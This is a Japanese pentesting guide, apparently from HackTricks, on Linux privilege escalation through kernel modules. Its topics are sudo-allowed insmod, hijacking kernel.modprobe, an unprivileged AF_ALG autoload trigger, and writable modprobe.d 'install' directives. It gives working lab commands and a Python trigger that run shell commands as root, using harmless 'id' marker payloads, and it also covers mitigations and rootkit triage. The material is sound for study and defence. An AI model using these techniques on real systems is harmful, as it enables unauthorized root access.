# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>カーネルモジュールとmodprobeの悪用

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>カーネルモジュールとモジュール読み込みの設定不備

Linuxの権限昇格を調査する際、カーネルモジュールのサポートは影響の大きい領域です。署名なしモジュールに関するメッセージを、それだけで悪用可能と判断せず、実務上の次の問いに答えるために活用してください。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- 現在のユーザーは、`sudo`、ケーパビリティ、または書き込み可能なヘルパーパスを通じてモジュールを読み込めますか？
- モジュールの読み込みは引き続き有効ですか？
- モジュール署名の強制は無効になっていますか？
- モジュールのディレクトリやファイル、または`modprobe.d`の設定パスは書き込み可能ですか？<sup>[[16]](#references)</sup>
- 何が起きたかを確認するために、カーネルログを読めますか？

初期トリアージでは、次のモジュール状態、署名、ログ、モジュールツリーの確認から始めます。<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1`の場合、モジュールの読み込みもアンロードもできず、再起動するまで値を`0`に戻せません。<sup>[[1]](#references)</sup>
- カーネルのコマンドラインで`module.sig_enforce=1`が指定されている場合、または`CONFIG_MODULE_SIG_FORCE=y`が設定されている場合、有効な署名付きモジュールが必要です。そうでなければ、署名なしモジュールが読み込まれ、カーネルにtaintが付く可能性があります。<sup>[[2]](#references)</sup>
- `dmesg_restrict=0`では`dmesg`へのアクセスは制限されません。値が`1`の場合、アクセスには`CAP_SYSLOG`が必要です。<sup>[[1]](#references)</sup>
- `/lib/modules/$(uname -r)/`配下の書き込み可能なパスは危険です。モジュールの読み込み時に`modprobe`がこのツリーと依存関係データを検索するためです。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>モジュールの読み込みとカーネル出力の確認

ローカルモジュールを読み込む正当な権限がある場合、`insmod`は指定した`.ko`ファイルそのものを挿入します。読み込みの一環としてモジュールの初期化関数が実行され、`printk()`で出力されたメッセージはカーネルログバッファに記録されます。通常は`dmesg`で読み取ります。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

最小限の調査ワークフローでは、メタデータの確認に`modinfo`を使い、モジュールの読み込みと削除に`insmod`と`rmmod`を使い、読み込み状態の確認に`lsmod`を使い、カーネルログの確認に`dmesg`を使います。<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

`sudo -l`で`insmod`、`modprobe`、またはそれらを呼び出すラッパーの実行が許可されている場合は、重大なリスクとして扱ってください。`sudo -l`は実行ユーザーの権限を表示し、カーネルモジュールの読み込みには`CAP_SYS_MODULE`が必要です。ケーパビリティを直接利用する方法については、[Linux capabilities](../interesting-files-permissions/linux-capabilities.md#cap_sys_module)を参照してください。<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>sudoで許可された`insmod`

ユーザーに`insmod`の実行を許可するsudoルールは、通常の管理用ヘルパーの実行を許可することとは比較になりません。挿入の一環としてモジュールの初期化コードが実行されるため、実務上確認すべきなのは、このユーザーが読み込むモジュールを選択または変更できるかどうかです。<sup>[[3]](#references)</sup>

次の一般的な調査手順では、候補モジュールについて、確認、読み込み、状態確認、ログ確認、削除の各チェックを繰り返します。<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

ユーザーが任意の`.ko`ファイルを提供できる場合、許可を得た評価では、このルールをシステム全体の完全な侵害につながるものとして扱うべきです。より安全な運用方法は、sudoを通じたモジュール読み込みの委任を避けることです。避けられない場合は、正確なパス、所有者、権限、署名ポリシー、削除手順を制限してください。<sup>[[3]](#references)[[10]](#references)</sup>

制御されたラボで安全なモジュールビルドのパターンを示すため、最小限のソースとMakefileを以下に示します。`make -C /lib/modules/$(uname -r)/build M=$PWD`形式は、外部モジュール向けにカーネルが文書化しているkbuildのワークフローに従います。<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

ビルドとロードは許可されたラボ内でのみ行ってください。kbuildが外部モジュールをビルドし、ロード／削除コマンドはカーネルモジュールのインターフェースを呼び出します。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>`kernel.modprobe` / `modprobe_path`の悪用チェック

`kernel.modprobe`は、カーネルがモジュールの自動ロード要求時に実行するユーザー空間ヘルパーを指定します。このsysctlが影響するのは自動ロードであり、明示的なモジュール挿入ではありません。攻撃者がこれを、書き込み可能な実行ファイルのパスに変更してモジュール要求を発生させられる場合、そのヘルパーが特権でのコード実行経路になります。空文字列に設定すると自動ロード要求は無効になります。`CONFIG_STATIC_USERMODEHELPER=y`の場合、空でない値を設定しても、コンパイル時に組み込まれた静的ヘルパーのパスで上書きされます。<sup>[[1]](#references)</sup>

カーネルのsysctlインターフェースで現在のヘルパーのパスを確認し、対象ファイルの所有者とモードを調べてください。<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

sysctl、委任されたsudoルール、またはファイルケイパビリティを変更できるか確認してください。<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

以下はラボ専用のパターンです。ヘルパーのパスを変更し、文書化されたモジュール自動ロード要求を発生させます。隔離された許可済みのシステムでのみ使用してください。<sup>[[1]](#references)</sup>

現在のLinuxカーネルでは、汎用的なトリガーとして未知の実行ファイルを使わないでください。従来のカスタムバイナリ形式によるモジュール自動ロードはLinux 6.14で削除されました。一方、カーネルのドキュメントでは、未知のファイルシステム型がモジュール自動ロード要求の経路として示されています。<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

強化されたシステムでは、権限によって非特権ユーザーによる`kernel.modprobe`への書き込みが禁止されている場合、ヘルパーのパスが書き込み不可の場合、またはモジュール自動ロードが無効になっている場合、この操作は失敗するはずです。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>非特権AF_ALG自動ロードトリガー

上記のファイルシステムトリガーでは、特権が必要な`mount`を使います。<sup>[[1]](#references)</sup> AF_ALGソケットが利用可能な場合は、非特権ユーザーが代わりに、意図的に存在しない型にソケットをバインドできます。<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()`は続いて`request_module()`を介して`algif-<type>`を要求し、設定済みのモジュールヘルパーを呼び出します。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> この方法は、従来の未知のバイナリ形式による自動ロードがLinux 6.14で削除された後も機能します。自動ロード。<sup>[[11]](#references)[[17]](#references)</sup> 型が存在しないため、`bind()`が失敗するのは想定どおりです。ソケットの戻り値ではなく、ヘルパーの副作用を確認してください。<sup>[[17]](#references)[[18]](#references)</sup>

許可されたラボでは、まず制御下のヘルパーまたは`modprobe.d`ルールを用意し、その後`sudo`や`CAP_SYS_MODULE`を使わずに要求を1回発生させます。<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6以降では、AF_ALGの`(type, name)`バインドタプルを使用できます。<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

この経路には、使用可能なAF_ALGソケットと空でない`kernel.modprobe`が必要です。<sup>[[1]](#references)[[18]](#references)</sup> `/proc/sys/crypto/af_alg_restrict`があるカーネルでは、値が`2`だとAF_ALGソケットの作成が無効になります。値が`1`の場合、アルゴリズムは制限されますが、`alg_bind()`での存在しない型の要求は阻止されません。<sup>[[18]](#references)[[21]](#references)</sup> LSMがヘルパーの呼び出し前にモジュール要求を拒否する場合があります。<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>書き込み可能な`modprobe.d`設定と`sudo modprobe -C`

モジュールを解決する前に、`modprobe`は`/etc/modprobe.d`、`/run/modprobe.d`、`/usr/local/lib/modprobe.d`、`/usr/lib/modprobe.d`、`/lib/modprobe.d`などの設定ディレクトリから、優先順位に従って`.conf`ファイルを読み込みます。優先順位の高いディレクトリに同名のファイルがあると、優先順位の低いディレクトリにあるファイルがシャドーイングされます。さらに重要なのは、`install <module> <command>`ディレクティブがモジュールを挿入する**代わりに**任意のシェルコマンドを実行することです。したがって、書き込み可能な設定パスは、後に特権で`modprobe`を実行するユーザーの資格情報でコマンドを遅延実行する経路になり得ます。カーネルモジュール署名の強制は、このユーザー空間コマンドを認証しません。<sup>[[16]](#references)</sup>

ディレクトリとファイルの権限を監査し、実効設定を確認してください。`modprobe -n -v`は、ドライランモードではモジュールを挿入せず、`install`/`remove`コマンドも実行しないため、安全に解決内容を確認できます。旧式の`--showconfig`表記は、現行のkmodドキュメントでkmod 36以降に削除予定とされているため、`modprobe -c`を優先してください。<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

`modprobe`を制限なく実行できるsudoルールは、任意の`.ko`ファイルが署名検証を通過できない場合でも悪用可能です。`-C`で攻撃者が制御する設定ディレクトリを指定すると、sudoで起動したプロセスがそこにある`install`コマンドを実行できるためです。<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

カーネルのヘルパーから参照できる`modprobe.d`ディレクトリが書き込み可能であれば、同じ[AF_ALG自動ロードトリガー](#unprivileged-af_alg-autoload-trigger)によって、`install algif-htprobe`ディレクティブを直ちに実行できます、管理者が`modprobe`を呼び出すのを待つことなく。<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> 許可されたラボ環境では、書き込み可能な`.conf`に無害なマーカーコマンドを記述し、`modprobe -n -v algif-htprobe`で解決内容を確認してから、上記のトリガーを実行してください。<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1`とモジュール署名の強制は、モジュールの挿入を阻止しますが、ユーザー空間の`install`コマンドは阻止しません。空の`kernel.modprobe`またはAF_ALGパスのブロックは、この自動ロード経路を防止します。<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

緩和策として、引数を制限しない`modprobe`の実行権限をsudoで付与せず、すべての設定ディレクトリをroot所有かつ書き込み不可にし、想定外の`install`/`remove`ディレクティブを確認してください。信頼できる管理作業で、特定のモジュールについてこのようなディレクティブを無視する必要がある場合、`modprobe --ignore-install`を使うと、指定したモジュールについては無視できます。ただし、依存モジュールに独自のコマンドが設定されている場合があります。<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>書き込み可能な`/lib/modules`の確認

書き込み可能なモジュールディレクトリは、後で`modprobe`がどのように実行されるかによって、モジュールの置き換え、悪意あるモジュールの配置、自動ロードの悪用を可能にすることがあります。`modprobe`は`/lib/modules/$(uname -r)`を検索し、モジュールの解決時には依存関係データを使用します。<sup>[[8]](#references)</sup>

稼働中のカーネルリリースのモジュールツリーにある、書き込み可能なモジュールファイルと依存関係・エイリアスのメタデータを確認してください。<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

書き込み可能なモジュールの内容が見つかった場合は、`modprobe`による依存関係の解決方法と、`modinfo`が報告するモジュールメタデータを調べてください。<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

防御上の注意事項:

- `/lib/modules`の所有者を`root:root`にし、ユーザーが書き込めないようにしてください。<sup>[[8]](#references)</sup>
- 運用上可能であれば、起動後に`kernel.modules_disabled=1`を設定してください。<sup>[[1]](#references)</sup>
- ロード可能なモジュールが必要なシステムでは、モジュール署名を強制してください。<sup>[[2]](#references)</sup>
- `/proc/sys/kernel/modprobe`、`/lib/modules`、`modprobe.d`設定ディレクトリへの書き込みと、想定外の`insmod`/`modprobe`の実行を監視してください。<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>モジュールベースのルートキットのトリアージ

悪意あるモジュールは、システムコール、VFSや`/proc`の表示、ネットワーク経路、認証情報の確認処理をフックして、プロセスやファイルを隠したり、通信をリダイレクトしたり、秘密情報を傍受したりできます。また、`lsmod`が表示するモジュール一覧から自身を削除することもできます。永続化には、`modprobe.d`のエイリアスやインストールルール、`/etc/modules-load.d`、systemdユニット、initramfsの内容、または正規の`.ko`ファイルの置き換えが使われることがあります。通常の`lsmod`の結果は有用な証拠ですが、カーネルレベルで侵害されていると、カーネルが提供する一覧の信頼性が損なわれる可能性があります。ロード済みモジュール、ディスク上のファイル、起動設定、モジュール読み込みログ、信頼できる外部テレメトリを相互に照合してください。

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

予期しないモジュール名、パス、依存関係、シグネチャ、読み込み時間を確認します。カーネルの汚染や署名されていないモジュールに関するメッセージは手掛かりであり、ルートキットの証拠ではありません。ルートキットが疑われる場合は、稼働中のカーネル出力に頼る前に、信頼できるイメージまたはリカバリー環境から証拠を収集してください。[カーネル脆弱性評価](kernel-vulnerability-assessment.md)のページでは、tracefsや固定されたBPFオブジェクトを含む、設定と診断情報の露出について説明しています。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [/proc/sys/kernel/ のドキュメント — Linuxカーネルドキュメント](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [カーネルモジュール署名機能 — Linuxカーネルドキュメント](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [ドライバーの基本 — Linuxカーネルドキュメント](https://docs.kernel.org/driver-api/basics.html)
- [6] [printkによるメッセージの記録 — Linuxカーネルドキュメント](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [外部モジュールのビルド — Linuxカーネルドキュメント](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [タグ「execve-v6.14-rc1」のマージ — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [modprobe_path手法の復活：search_binary_handler()パッチの回避 — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALGのバインドとモジュール要求 — Linuxカーネルソース](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [モジュールヘルパーの呼び出し — Linuxカーネルソース](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Pythonドキュメント](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Linux カーネルのドキュメント](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
